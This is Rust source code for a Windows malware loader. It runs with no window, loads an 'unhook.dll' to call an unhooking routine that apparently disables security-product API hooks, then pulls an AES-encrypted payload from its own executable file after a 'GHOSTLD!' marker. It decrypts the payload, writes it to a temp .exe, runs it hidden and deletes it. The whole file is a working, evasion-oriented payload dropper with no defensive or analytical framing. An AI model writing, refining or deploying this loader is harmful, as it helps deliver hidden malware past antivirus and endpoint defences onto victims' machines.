#![windows_subsystem = "windows"]

use std::os::windows::process::CommandExt;
use std::process::Command;
use std::ffi::c_void;
use aes::Aes256;
use cbc::Decryptor;
use cipher::{block_padding::Pkcs7, BlockDecryptMut, KeyIvInit};
use std::fs;
use std::mem;

const MAGIC: &[u8; 8] = b"GHOSTLD!";

fn find_last(haystack: &[u8], needle: &[u8]) -> Option<usize> {
    haystack.windows(needle.len()).rposition(|w| w == needle)
}

fn hex_decode(s: &[u8]) -> Option<Vec<u8>> {
    let mut out = Vec::with_capacity(s.len() / 2);
    let mut i = 0;
    while i + 1 < s.len() {
        let hi = (s[i] as char).to_digit(16)?;
        let lo = (s[i + 1] as char).to_digit(16)?;
        out.push((hi * 16 + lo) as u8);
        i += 2;
    }
    Some(out)
}

// Windows API declarations
extern "system" {
    fn LoadLibraryA(lpFileName: *const i8) -> *mut c_void;
    fn GetProcAddress(hModule: *mut c_void, lpProcName: *const i8) -> *mut c_void;
    fn FreeLibrary(hModule: *mut c_void) -> BOOL;
}

type BOOL = i32;

#[cfg(windows)]
fn main() {
    // 1. Load unhooking DLL from same directory
    unsafe {
        let mut exe_path = std::env::current_exe().unwrap().to_string_lossy().to_string();
        exe_path.truncate(exe_path.rfind('\\').unwrap_or(exe_path.len()));
        exe_path.push_str("\\unhook.dll");

        let dll_bytes = exe_path.into_bytes();
        let dll_ptr = dll_bytes.as_ptr() as *const i8;
        let hmod = LoadLibraryA(dll_ptr);
        
        if !hmod.is_null() {
            let func_name = b"InitializeUnhooks\0";
            let proc_addr = GetProcAddress(hmod, func_name.as_ptr() as *const i8);
            
            if !proc_addr.is_null() {
                // ✅ FIX: Use "system" instead of "winapi"
                let init_fn: extern "system" fn() -> BOOL = mem::transmute(proc_addr);
                init_fn();
            }
            
            FreeLibrary(hmod);
        }
    }

    // 2. Read Self
    let exe_path = match std::env::current_exe() {
        Ok(p) => p,
        Err(_) => return,
    };
    
    let data = match fs::read(&exe_path) {
        Ok(d) => d,
        Err(_) => return,
    };

    // 3. Find Payload
    let pos = match find_last(&data, MAGIC) {
        Some(p) => p + MAGIC.len(),
        None => return,
    };

    if pos + 80 > data.len() { return; }

    let key_hex = &data[pos..pos + 64];
    let iv = &data[pos + 64..pos + 80];
    let ciphertext = &data[pos + 80..];

    // 4. Decrypt Payload
    let key = match hex_decode(key_hex) {
        Some(k) if k.len() == 32 => k,
        _ => return,
    };

    let decryptor = match Decryptor::<Aes256>::new_from_slices(&key, iv) {
        Ok(d) => d,
        Err(_) => return,
    };

    let mut buf = vec![0u8; ciphertext.len()];
    let plaintext = match decryptor.decrypt_padded_b2b_mut::<Pkcs7>(ciphertext, &mut buf) {
        Ok(p) => p.to_vec(),
        Err(_) => return,
    };

    // 5. Write to temp and spawn hidden
    let temp_name = format!("~{}.exe", std::process::id());
    let temp_path = std::env::temp_dir().join(temp_name);

    fs::write(&temp_path, &plaintext).ok();

    if let Ok(mut child) = Command::new(&temp_path)
        .creation_flags(0x08000000) // CREATE_NO_WINDOW
        .spawn()
    {
        let _ = child.wait();
        fs::remove_file(&temp_path).ok();
    }
}
